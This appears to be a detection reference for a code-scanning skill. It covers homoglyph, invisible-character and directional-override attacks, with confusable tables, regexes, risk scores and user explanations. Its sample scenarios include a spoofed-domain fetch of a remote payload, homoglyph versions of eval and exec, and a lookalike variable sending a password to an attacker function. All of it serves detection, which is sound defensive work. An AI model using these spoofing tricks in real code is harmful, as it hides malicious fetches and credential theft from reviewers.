# Homoglyph & Unicode Attack Detection

This document defines patterns for detecting homoglyph attacks, Unicode spoofing, and invisible character injection.

**Severity: HIGH** - These attacks are almost always intentionally malicious.

---

## What Are Homoglyph Attacks?

Homoglyphs are characters that look identical or nearly identical to other characters but have different Unicode codepoints. Attackers use them to:

- Spoof URLs: `gіthub.com` (Cyrillic 'і') looks like `github.com`
- Hide malicious variable names: `pаssword` (Cyrillic 'а') vs `password`
- Evade pattern matching: Security tools looking for "eval" won't catch "еval" (Cyrillic 'е')

---

## Confusable Character Mapping

### Cyrillic to Latin (Most Common)

| Latin | Cyrillic | Unicode | Visual |
|-------|----------|---------|--------|
| a | а | U+0430 | Identical |
| c | с | U+0441 | Identical |
| e | е | U+0435 | Identical |
| o | о | U+043E | Identical |
| p | р | U+0440 | Identical |
| x | х | U+0445 | Identical |
| y | у | U+0443 | Identical |
| i | і | U+0456 | Identical (Ukrainian) |
| s | ѕ | U+0455 | Identical (Macedonian) |
| j | ј | U+0458 | Identical |
| h | һ | U+04BB | Nearly identical |
| k | к | U+043A | Similar |
| m | м | U+043C | Similar |
| n | п | U+043F | Similar |
| t | т | U+0442 | Similar |
| w | ш | U+0448 | Similar |

### Greek to Latin

| Latin | Greek | Unicode | Visual |
|-------|-------|---------|--------|
| A | Α | U+0391 | Identical |
| B | Β | U+0392 | Identical |
| E | Ε | U+0395 | Identical |
| H | Η | U+0397 | Identical |
| I | Ι | U+0399 | Identical |
| K | Κ | U+039A | Identical |
| M | Μ | U+039C | Identical |
| N | Ν | U+039D | Identical |
| O | Ο | U+039F | Identical |
| P | Ρ | U+03A1 | Identical |
| T | Τ | U+03A4 | Identical |
| X | Χ | U+03A7 | Identical |
| Y | Υ | U+03A5 | Identical |
| Z | Ζ | U+0396 | Identical |
| o | ο | U+03BF | Identical |
| v | ν | U+03BD | Nearly identical |

### Other Scripts

| Latin | Other | Unicode | Script |
|-------|-------|---------|--------|
| i | ı | U+0131 | Turkish dotless i |
| l | ӏ | U+04CF | Cyrillic palochka |
| l | Ӏ | U+04C0 | Cyrillic palochka (capital) |
| g | ɡ | U+0261 | Latin phonetic |
| a | ɑ | U+0251 | Latin phonetic alpha |
| 0 | О | U+041E | Cyrillic capital O |
| 1 | l | - | Latin lowercase L |
| 1 | І | U+0406 | Cyrillic capital I |

---

## Invisible Characters

These characters are invisible but can hide in code to evade detection or alter behavior.

### Zero-Width Characters

| Character | Unicode | Name | Risk |
|-----------|---------|------|------|
| ​ | U+200B | Zero-width space | Hide code structure |
| ‌ | U+200C | Zero-width non-joiner | Break ligatures invisibly |
| ‍ | U+200D | Zero-width joiner | Force ligatures invisibly |
| ⁠ | U+2060 | Word joiner | Invisible word break control |
| ​ | U+FEFF | Byte order mark | Can appear mid-file |

### Directional Override Characters (CRITICAL)

| Character | Unicode | Name | Risk |
|-----------|---------|------|------|
| ‮ | U+202E | Right-to-left override | **REVERSE TEXT DISPLAY** |
| ‭ | U+202D | Left-to-right override | Override text direction |
| ‫ | U+202B | Right-to-left embedding | Embed RTL text |
| ‪ | U+202A | Left-to-right embedding | Embed LTR text |
| ‬ | U+202C | Pop directional formatting | End directional override |

**Critical Warning:** U+202E can make code appear completely different than what it actually does:
```
// What you see: if (isAdmin) { deleteUser() }
// What executes: if (isAdmin) { }deleteUser( )
```

### Other Problematic Characters

| Character | Unicode | Name | Risk |
|-----------|---------|------|------|
| ­ | U+00AD | Soft hyphen | Invisible in most fonts |
|   | U+00A0 | Non-breaking space | Looks like regular space |
|   | U+2000-U+200A | Various spaces | Different width spaces |
| ⠀ | U+2800 | Braille blank | Invisible character |

---

## Detection Patterns

### Pattern 1: Mixed Script Detection

Flag any identifier containing characters from multiple Unicode scripts:

```
# Regex to detect non-ASCII in identifiers
/[a-zA-Z_$][a-zA-Z0-9_$]*/ containing any character where:
  - Character is NOT in Basic Latin (U+0000-U+007F)
  - Character is NOT a standard Unicode letter that matches script of other chars
```

**Examples to flag:**
- `gіthub` - Latin 'g', 't', 'h', 'u', 'b' with Cyrillic 'і'
- `passwoрd` - Latin letters with Cyrillic 'р'
- `evаl` - Latin 'e', 'v', 'l' with Cyrillic 'а'

### Pattern 2: Homoglyph URL Detection

Check all URLs for non-ASCII characters that look like ASCII:

```
# High-value targets to check
github.com → gіthub.com, githυb.com, ɡithub.com
npmjs.com → nрmjs.com, npmјs.com
googleapis.com → gοοgleapis.com (Greek omicron)
```

### Pattern 3: Invisible Character Detection

Flag ANY occurrence of invisible Unicode characters:

```
# Regex for invisible characters
/[\u200B-\u200D\u2060\uFEFF\u202A-\u202E\u00AD]/
```

### Pattern 3b: Confusable Character Detection

Flag characters from these additional Unicode ranges that look like Latin/ASCII:

```
# Mathematical Unicode lookalikes (U+1D400-U+1D7FF)
# These contain bold, italic, script, monospace variants of A-Z, a-z, 0-9
# Example: Mathematical bold A (U+1D400) looks like regular A
/[\u{1D400}-\u{1D7FF}]/u

# Fullwidth Latin characters (U+FF01-U+FF5E)
# These are full-width versions of ASCII ! through ~
# Example: fullwidth a (U+FF41) looks like regular a
/[\uFF01-\uFF5E]/

# Combining the invisible + confusable detection:
# Full detection regex (covers invisible, directional, and confusable ranges):
/[\u200B-\u200D\u2060\uFEFF\u202A-\u202E\u00AD\u0400-\u04FF\u0370-\u03FF\uFF01-\uFF5E]|[\u{1D400}-\u{1D7FF}]/u
```

The last regex above covers:
- Invisible/directional characters (U+200B-U+202E, U+2060, U+FEFF, U+00AD)
- Cyrillic block (U+0400-U+04FF) - catches all Cyrillic lookalikes
- Greek block (U+0370-U+03FF) - catches all Greek lookalikes
- Fullwidth Latin (U+FF01-U+FF5E) - catches fullwidth ASCII imitations
- Mathematical symbols (U+1D400-U+1D7FF) - catches math-styled letter variants

### Pattern 4: Dangerous Keyword Evasion

Check for homoglyph versions of dangerous functions:

```
# Functions attackers try to hide
eval → еval, evаl, еvаl
exec → еxec, exеc
fetch → fеtch, fetсh
require → rеquire, requirе
import → іmport, impоrt
```

---

## Scoring Guide

**Canonical scoring is defined in SKILL.md. These values MUST match the master table there.**

| Finding | Risk Score | Reason |
|---------|------------|--------|
| Any Cyrillic in code | +5 | Almost never legitimate in Western code |
| Mixed scripts in identifier | +5 | Strong indicator of spoofing |
| U+202E (RTL override) | +5 | Almost always malicious (scores stack, capped at 10) |
| Any invisible character | +3 | Potential code hiding |
| Homoglyph in URL | +5 | URL spoofing attempt |
| Non-ASCII in function name | +3 | Possible evasion technique |

---

## Detection Algorithm

When analyzing a file:

1. **Scan for invisible characters**
   - Search for any character in ranges: U+200B-U+200D, U+202A-U+202E, U+2060, U+FEFF, U+00AD
   - If found: CRITICAL WARNING

2. **Scan for non-ASCII in code**
   - Identify all identifiers (variable names, function names)
   - Check each character's Unicode block
   - If mixed Latin + Cyrillic/Greek: HIGH WARNING

3. **Check URLs for homoglyphs**
   - Extract all URLs from code
   - Normalize to ASCII (punycode)
   - Compare against known domain allowlist
   - If mismatch: HIGH WARNING

4. **Check for keyword evasion**
   - Look for dangerous keywords (eval, exec, etc.)
   - Also look for homoglyph variants
   - If homoglyph variant found: CRITICAL WARNING

---

## Plain Language Explanations

When reporting to users, use these explanations:

| Finding | User-Friendly Explanation |
|---------|---------------------------|
| Cyrillic characters | "This code contains characters that look like English letters but are actually from a different alphabet (Cyrillic). This is a technique used to hide malicious code." |
| Invisible characters | "This code contains invisible characters that could be hiding malicious code or changing how the code behaves." |
| RTL override | "CRITICAL: This code contains a special character that can make text display in reverse, making malicious code appear harmless." |
| Homoglyph URL | "This code contains a URL that looks like a trusted website but is actually a fake lookalike." |

---

## Common Attack Scenarios

### Scenario 1: Fake GitHub URL
```javascript
// Looks like: github.com
// Actually: gіthub.com (Cyrillic і)
fetch('https://gіthub.com/malicious/payload.js')
```

### Scenario 2: Hidden eval()
```javascript
// Looks harmless, but еval is Cyrillic
const safe = еval(userInput);
```

### Scenario 3: RTL Override Attack
```javascript
// Display shows: if (isAdmin) { /* admin code */ }
// Actually runs: if (isAdmin) { }/* admin code */
// The comment markers are reversed!
```

### Scenario 4: Credential Variable Spoofing
```javascript
// password (real) vs pаssword (fake with Cyrillic а)
const password = "secret123";
const pаssword = sendToAttacker(password); // Looks like duplicate
```

---

## References

- [Unicode Security Mechanisms](https://unicode.org/reports/tr39/)
- [IDN Homograph Attack](https://en.wikipedia.org/wiki/IDN_homograph_attack)
- [Trojan Source Attack](https://trojansource.codes/)
- [confusables.txt from Unicode](https://www.unicode.org/Public/security/latest/confusables.txt)
